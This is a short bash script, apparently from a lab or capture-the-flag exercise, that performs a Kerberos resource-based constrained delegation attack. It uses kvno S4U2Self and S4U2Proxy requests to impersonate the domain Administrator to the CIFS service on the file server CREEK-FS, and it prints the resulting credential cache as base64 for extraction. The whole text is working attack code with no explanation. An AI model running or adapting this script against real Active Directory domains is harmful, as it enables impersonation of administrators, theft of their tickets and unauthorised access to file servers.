#!/bin/bash
export KRB5CCNAME=/tmp/rbcd.cc
echo '--- s4u2self (-U) to self'
kvno -U Administrator 'RBCDBOT$@CREEK.CYPHER.LOCAL' 2>&1 | head -4
echo '--- klist after u2self'
klist 2>&1 | tail -8
echo '--- s4u2proxy (-I) to cifs/CREEK-FS'
kvno -I Administrator cifs/CREEK-FS.creek.cypher.local 2>&1 | head -6
echo '--- klist final'
klist 2>&1 | tail -12
echo '---B64START'
base64 -w0 /tmp/rbcd.cc
echo
echo '---B64END'
